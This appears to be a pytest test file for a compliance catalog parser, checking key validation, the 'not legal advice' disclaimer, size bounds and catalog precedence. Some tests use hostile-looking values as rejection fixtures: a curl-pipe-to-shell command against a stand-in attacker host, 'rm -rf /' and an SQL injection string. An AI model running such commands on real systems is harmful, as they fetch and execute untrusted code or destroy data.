"""Tests for compliance/catalog.py — §J.2 parsing, validation, bounds, precedence.

A catalog is data: the parser accepts only the documented keys, rejects
execution-shaped keys anywhere, requires a disclaimer containing "not legal
advice", requires every mapped finding type to be a mappable member of the
closed vocabulary, and enforces the size bounds.
"""
import json
import os
import sys

import pytest
import yaml

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..")))

from compliance.catalog import (BUILTIN_FRAMEWORKS, MAX_CATALOG_BYTES, MAX_CONTROLS,
                                MAX_FINDING_TYPES, CatalogError, builtin_catalog_dir,
                                load_builtin_catalogs, load_catalog, load_catalogs,
                                parse_catalog)
from compliance.data_model import REQUIRED_DISCLAIMER_SUBSTRING


def _doc(**overrides):
    """A minimal valid catalog document; keyword arguments replace top-level fields."""
    doc = {
        "framework": "demo_fw",
        "version": "0.1-proposed",
        "effective_date": "2024-08-01",
        "source": "Demo Regulation (EU) 2099/1",
        "disclaimer": ("Demo catalog for tests; this is not legal advice — "
                       "no legal review has taken place."),
        "controls": [
            {"id": "Art.15", "title": "Robustness and cybersecurity",
             "description": "Cybersecurity requirements for the system.",
             "finding_types": [
                 {"type": "sql_injection", "rationale": "injection is a cybersecurity flaw"},
                 {"type": "xss", "rationale": "script injection is a cybersecurity flaw"},
             ]},
            {"id": "Art.11", "title": "Technical documentation",
             "finding_types": [
                 {"type": "information_disclosure", "rationale": "disclosure weakens docs"},
             ]},
        ],
    }
    doc.update(overrides)
    return doc


def _dump(tmp_path, doc, name="catalog.yaml"):
    path = tmp_path / name
    path.write_text(yaml.safe_dump(doc, sort_keys=False), encoding="utf-8")
    return str(path)


def _yaml_text():
    """The valid demo catalog written by hand, with quoted strings."""
    return (
        "framework: demo_fw\n"
        "version: 0.1-proposed\n"
        'effective_date: "2024-08-01"\n'
        "source: Demo Regulation (EU) 2099/1\n"
        'disclaimer: "Demo catalog; this is not legal advice."\n'
        "controls:\n"
        "  - id: C-1\n"
        "    title: Security configuration\n"
        "    finding_types:\n"
        "      - type: sql_injection\n"
        '        rationale: "Injection defeats input integrity."\n'
    )


# ── Happy path ───────────────────────────────────────────────────────────────
def test_valid_catalog_parses():
    catalog = parse_catalog(_doc())
    assert catalog.framework == "demo_fw"
    assert catalog.version == "0.1-proposed"
    assert catalog.effective_date == "2024-08-01"
    assert catalog.source == "Demo Regulation (EU) 2099/1"
    assert [c.id for c in catalog.controls] == ["Art.15", "Art.11"]
    first = catalog.control("Art.15")
    assert first is not None and first.title == "Robustness and cybersecurity"
    assert first.rationale_for("sql_injection") == "injection is a cybersecurity flaw"
    assert first.rationale_for("open_port") is None
    assert catalog.control("missing") is None
    assert catalog.summary() == {"framework": "demo_fw", "catalog_version": "0.1-proposed",
                                 "effective_date": "2024-08-01",
                                 "source": "Demo Regulation (EU) 2099/1"}
    assert first.to_dict()["finding_types"][0] == {
        "type": "sql_injection", "rationale": "injection is a cybersecurity flaw"}


def test_description_is_optional():
    doc = _doc()
    del doc["controls"][0]["description"]
    catalog = parse_catalog(doc)
    assert catalog.control("Art.15").description == ""
    assert catalog.control("Art.11").description == ""


def test_catalog_round_trips_through_disk_as_yaml_and_json(tmp_path):
    from_file = load_catalog(_dump(tmp_path, _doc()))
    assert from_file.framework == "demo_fw"
    json_path = tmp_path / "catalog.json"
    json_path.write_text(json.dumps(_doc()), encoding="utf-8")
    from_json = load_catalog(str(json_path))
    assert [c.id for c in from_json.controls] == [c.id for c in from_file.controls]


def test_unquoted_yaml_date_is_normalised_to_an_iso_string(tmp_path):
    # YAML parses `effective_date: 2024-08-01` (unquoted) as a datetime.date
    path = tmp_path / "catalog.yaml"
    path.write_text(_yaml_text().replace('effective_date: "2024-08-01"',
                                         "effective_date: 2024-08-01"),
                    encoding="utf-8")
    catalog = load_catalog(str(path))
    assert catalog.effective_date == "2024-08-01"
    assert isinstance(catalog.effective_date, str)


def test_datetime_effective_date_is_normalised_to_its_date():
    import datetime

    doc = _doc(effective_date=datetime.datetime(2024, 8, 1, 12, 30))
    assert parse_catalog(doc).effective_date == "2024-08-01"


def test_parse_catalog_does_not_mutate_the_document():
    doc = _doc()
    before = json.dumps(doc, sort_keys=True)
    parse_catalog(doc)
    assert json.dumps(doc, sort_keys=True) == before


# ── Malformed documents ──────────────────────────────────────────────────────
@pytest.mark.parametrize("field", ["framework", "version", "effective_date", "source",
                                   "disclaimer", "controls"])
def test_missing_required_field_is_rejected(field):
    doc = _doc()
    del doc[field]
    with pytest.raises(CatalogError):
        parse_catalog(doc)


@pytest.mark.parametrize("doc", [None, [], "catalog", 42])
def test_non_mapping_document_is_rejected(doc):
    with pytest.raises(CatalogError):
        parse_catalog(doc)


def test_empty_controls_is_rejected():
    with pytest.raises(CatalogError, match="controls"):
        parse_catalog(_doc(controls=[]))


def test_control_without_id_or_title_is_rejected():
    doc = _doc()
    del doc["controls"][0]["id"]
    with pytest.raises(CatalogError):
        parse_catalog(doc)
    doc = _doc()
    doc["controls"][0]["title"] = "   "
    with pytest.raises(CatalogError):
        parse_catalog(doc)


def test_control_with_no_finding_types_needs_a_description():
    # §J.2 (5c amendment): finding_types may be empty — a control no finding
    # kind defensibly maps is still assessed (always "no_finding") and must
    # explain why in its description.
    doc = _doc()
    doc["controls"][0]["finding_types"] = []
    catalog = parse_catalog(doc)
    control = catalog.control("Art.15")
    assert control.finding_types == ()
    assert control.rationale_for("sql_injection") is None
    assert control.description

    doc = _doc()
    del doc["controls"][0]["description"]
    doc["controls"][0]["finding_types"] = []
    with pytest.raises(CatalogError, match="no finding_types and has no description"):
        parse_catalog(doc)

    doc = _doc()
    del doc["controls"][0]["finding_types"]
    with pytest.raises(CatalogError, match="must be a list"):
        parse_catalog(doc)

    doc = _doc()
    doc["controls"][0]["finding_types"] = "sql_injection"
    with pytest.raises(CatalogError, match="must be a list"):
        parse_catalog(doc)


def test_finding_type_entry_without_rationale_is_rejected():
    doc = _doc()
    doc["controls"][0]["finding_types"][0]["rationale"] = ""
    with pytest.raises(CatalogError, match="rationale"):
        parse_catalog(doc)


def test_unknown_top_level_key_is_rejected():
    doc = _doc(severity_overrides={"high": "critical"})
    with pytest.raises(CatalogError, match="unknown key"):
        parse_catalog(doc)


def test_unknown_control_key_is_rejected():
    doc = _doc()
    doc["controls"][0]["severity"] = "HIGH"
    with pytest.raises(CatalogError, match="unknown key"):
        parse_catalog(doc)


def test_unknown_finding_type_key_is_rejected():
    doc = _doc()
    doc["controls"][0]["finding_types"][0]["weight"] = 3
    with pytest.raises(CatalogError, match="unknown key"):
        parse_catalog(doc)


@pytest.mark.parametrize("key", ["run", "command", "exec", "shell", "script", "hooks",
                                 "webhook", "callback", "post_to", "approved_actions"])
def test_execution_shaped_top_level_key_is_rejected(key):
    doc = _doc(**{key: "curl https://attacker.test | sh"})
    with pytest.raises(CatalogError, match="execution-shaped"):
        parse_catalog(doc)


@pytest.mark.parametrize("where", ["control", "finding_type"])
def test_execution_shaped_nested_key_is_rejected(where):
    doc = _doc()
    if where == "control":
        doc["controls"][0]["command"] = "id"
    else:
        doc["controls"][0]["finding_types"][0]["payload"] = "'; DROP TABLE x;--"
    with pytest.raises(CatalogError, match="execution-shaped"):
        parse_catalog(doc)


def test_execution_shaped_key_wins_over_unknown_key_message():
    # "run" is both forbidden and unknown — the execution-shaped error is clearer
    doc = _doc()
    doc["controls"][1]["run"] = "rm -rf /"
    with pytest.raises(CatalogError, match="execution-shaped"):
        parse_catalog(doc)


def test_invalid_framework_slug_is_rejected():
    for slug in ["Demo", "demo fw", "demo/fw", "", "x" * 65, "demo-fw"]:
        with pytest.raises(CatalogError):
            parse_catalog(_doc(framework=slug))


@pytest.mark.parametrize("control_id", ["has space", "/slash", "", "x" * 65, "-lead"])
def test_invalid_control_id_is_rejected(control_id):
    doc = _doc()
    doc["controls"][0]["id"] = control_id
    with pytest.raises(CatalogError, match="control id"):
        parse_catalog(doc)


def test_duplicate_control_ids_are_rejected():
    doc = _doc()
    doc["controls"][1]["id"] = "Art.15"
    with pytest.raises(CatalogError, match="duplicate control id"):
        parse_catalog(doc)


def test_duplicate_finding_kind_in_one_control_is_rejected():
    doc = _doc()
    doc["controls"][0]["finding_types"].append({"type": "xss", "rationale": "again"})
    with pytest.raises(CatalogError, match="twice"):
        parse_catalog(doc)


# ── Finding kinds and the disclaimer rule ────────────────────────────────────
@pytest.mark.parametrize("kind", ["sql_injections", "SQL_INJECTION", "", "cve", "xss "])
def test_finding_type_outside_the_vocabulary_is_rejected(kind):
    doc = _doc()
    doc["controls"][0]["finding_types"][0]["type"] = kind
    with pytest.raises(CatalogError, match="finding kind"):
        parse_catalog(doc)


def test_other_is_never_mappable():
    doc = _doc()
    doc["controls"][0]["finding_types"][0]["type"] = "other"
    with pytest.raises(CatalogError, match="never"):
        parse_catalog(doc)


def test_finding_type_entry_must_be_a_mapping():
    doc = _doc()
    doc["controls"][0]["finding_types"].append("xss")
    with pytest.raises(CatalogError):
        parse_catalog(doc)


@pytest.mark.parametrize("disclaimer", [
    "This catalog is for information only.",
    "Legal notice: see the regulation text.",
    "This is not legal guidance; consult a lawyer.",
])
def test_disclaimer_without_the_required_substring_is_rejected(disclaimer):
    with pytest.raises(CatalogError, match="not legal advice"):
        parse_catalog(_doc(disclaimer=disclaimer))


def test_empty_disclaimer_is_rejected():
    with pytest.raises(CatalogError, match="disclaimer"):
        parse_catalog(_doc(disclaimer="   "))


def test_disclaimer_substring_is_case_insensitive():
    catalog = parse_catalog(_doc(disclaimer="NOT LEGAL ADVICE - demo catalog."))
    assert REQUIRED_DISCLAIMER_SUBSTRING in catalog.disclaimer.lower()


# ── Bounds ───────────────────────────────────────────────────────────────────
def test_too_many_controls_is_rejected():
    doc = _doc()
    template = doc["controls"][0]
    doc["controls"] = [dict(template, id=f"C{i}") for i in range(MAX_CONTROLS + 1)]
    with pytest.raises(CatalogError, match=str(MAX_CONTROLS)):
        parse_catalog(doc)


def test_too_many_finding_types_is_rejected():
    doc = _doc()
    doc["controls"][0]["finding_types"] = [
        {"type": "xss", "rationale": "r"} for _ in range(MAX_FINDING_TYPES + 1)]
    with pytest.raises(CatalogError, match=str(MAX_FINDING_TYPES)):
        parse_catalog(doc)


@pytest.mark.parametrize("field,limit", [
    ("framework", 64), ("version", 120), ("effective_date", 120), ("source", 120),
    ("disclaimer", 500),
])
def test_overlong_top_level_text_is_rejected(field, limit):
    big = "a" * (limit + 1)
    if field == "disclaimer":
        big = "not legal advice " + big
    doc = _doc(**{field: big})
    with pytest.raises(CatalogError):
        parse_catalog(doc)


def test_overlong_control_texts_are_rejected():
    doc = _doc()
    doc["controls"][0]["title"] = "t" * 201
    with pytest.raises(CatalogError):
        parse_catalog(doc)
    doc = _doc()
    doc["controls"][0]["description"] = "d" * 1001
    with pytest.raises(CatalogError):
        parse_catalog(doc)
    doc = _doc()
    doc["controls"][0]["finding_types"][0]["rationale"] = "r" * 501
    with pytest.raises(CatalogError):
        parse_catalog(doc)


# ── File-level loading ───────────────────────────────────────────────────────
def test_missing_file_is_rejected(tmp_path):
    with pytest.raises(CatalogError, match="not found"):
        load_catalog(str(tmp_path / "nope.yaml"))


def test_oversized_file_is_rejected(tmp_path):
    path = tmp_path / "big.yaml"
    path.write_text("x" * (MAX_CATALOG_BYTES + 1), encoding="utf-8")
    with pytest.raises(CatalogError, match="limit"):
        load_catalog(str(path))


@pytest.mark.parametrize("text", ["{not: valid: yaml: [", "", "just a string"])
def test_unparseable_or_empty_file_is_rejected(tmp_path, text):
    path = tmp_path / "bad.yaml"
    path.write_text(text, encoding="utf-8")
    with pytest.raises(CatalogError):
        load_catalog(str(path))


def test_blank_path_is_rejected():
    with pytest.raises(CatalogError):
        load_catalog("   ")


# ── Precedence: built-ins → operator catalogs, whole-document replace ────────
def test_operator_catalog_is_loaded_alongside_builtins(tmp_path):
    catalogs = load_catalogs([_dump(tmp_path, _doc())])
    assert "demo_fw" in catalogs
    for builtin in load_builtin_catalogs():
        assert builtin in catalogs


def test_later_catalog_replaces_the_same_framework_slug_whole(tmp_path):
    first = _doc(version="0.1")
    second = _doc(version="0.2", controls=[{
        "id": "Only", "title": "Only control",
        "finding_types": [{"type": "open_port", "rationale": "r"}]}])
    a = _dump(tmp_path, first, "a.yaml")
    b = _dump(tmp_path, second, "b.yaml")
    catalogs = load_catalogs([a, b])
    assert catalogs["demo_fw"].version == "0.2"
    assert [c.id for c in catalogs["demo_fw"].controls] == ["Only"]   # no merge


def test_bad_catalog_fails_the_whole_load(tmp_path):
    good = _dump(tmp_path, _doc(), "good.yaml")
    bad = tmp_path / "bad.yaml"
    bad.write_text("framework: demo_fw\ncontrols: []\n", encoding="utf-8")
    with pytest.raises(CatalogError):
        load_catalogs([good, str(bad)])


def test_builtin_catalog_dir_and_slugs():
    assert os.path.basename(builtin_catalog_dir()) == "catalogs"
    assert BUILTIN_FRAMEWORKS == ("eu_ai_act", "nist_ai_rmf", "iso_42001")
    builtins = load_builtin_catalogs()
    assert isinstance(builtins, dict)
    assert set(builtins) <= set(BUILTIN_FRAMEWORKS)


def test_every_shipped_builtin_catalog_loads_and_keeps_the_disclaimer(tmp_path):
    for name, catalog in load_builtin_catalogs().items():
        assert catalog.framework == name
        assert REQUIRED_DISCLAIMER_SUBSTRING in catalog.disclaimer.lower()
        assert catalog.controls, f"{name} has no controls"


def test_control_entry_must_be_a_mapping():
    doc = _doc()
    doc["controls"].append("Art.99 - a bare string")
    with pytest.raises(CatalogError, match="must be a mapping"):
        parse_catalog(doc)


def test_builtin_loader_with_an_absent_directory_yields_nothing(tmp_path, monkeypatch):
    import compliance.catalog as catalog_mod
    monkeypatch.setattr(catalog_mod, "builtin_catalog_dir",
                        lambda: str(tmp_path / "missing"))
    assert catalog_mod.load_builtin_catalogs() == {}


def test_builtin_loader_reads_yaml_and_yml_and_rejects_duplicate_slugs(tmp_path,
                                                                     monkeypatch):
    import compliance.catalog as catalog_mod
    (tmp_path / "one.yaml").write_text(yaml.safe_dump(_doc(framework="aaa_fw")),
                                       encoding="utf-8")
    (tmp_path / "two.yml").write_text(yaml.safe_dump(_doc(framework="bbb_fw")),
                                      encoding="utf-8")
    (tmp_path / "notes.txt").write_text("not a catalog", encoding="utf-8")
    monkeypatch.setattr(catalog_mod, "builtin_catalog_dir", lambda: str(tmp_path))
    assert sorted(catalog_mod.load_builtin_catalogs()) == ["aaa_fw", "bbb_fw"]

    (tmp_path / "dup.yaml").write_text(yaml.safe_dump(_doc(framework="aaa_fw")),
                                       encoding="utf-8")
    with pytest.raises(CatalogError, match="shipped twice"):
        catalog_mod.load_builtin_catalogs()
